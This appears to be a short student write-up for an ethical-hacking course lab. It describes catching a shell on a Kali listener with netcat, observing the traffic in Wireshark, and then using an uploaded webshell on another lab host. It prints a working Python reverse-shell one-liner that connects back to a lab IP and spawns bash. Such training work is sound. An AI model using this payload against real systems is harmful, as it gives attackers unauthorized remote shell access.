# Deliverables
Deliverable 1:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/c69ca4ea-46f8-40c8-9819-f491982dea48)

Deliverable 2:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/ec3890d7-5906-4b73-9f94-7b42c685fa69)

Deliverable 3:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/879a925c-d3aa-4263-ba47-75b1ce65b094)

Deliverable 4:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/9341ac98-1c51-4740-be20-33ffc1b7dcbd)

# Steps
To start off, we first had to create a connection between our Kali box and a sec335-rocky box at 10.0.17.200. We did this by logging into the rocky computer using our cyber.local credentials and looking at our kali IP and starting a listening port on our kali computer using the command:

* nc -nlvp 4449

After this connection had been made we were able to run a wireshark capture to see what commands we ran. The wireshark capture of the TCP stream looks something similar to the photo below:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/12839b00-92b8-4a94-bc4e-c9272465faed)

After this we moved onto pippin and leveraging an uploaded webshell to connect in a similar way.



python3 -c "import sys, socket, os, pty;s=socket.socket(socket.AF_INET, socket.SOCK_STREAM);s.connect(('10.0.17.78',4449));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn('/bin/bash');"
# Reflection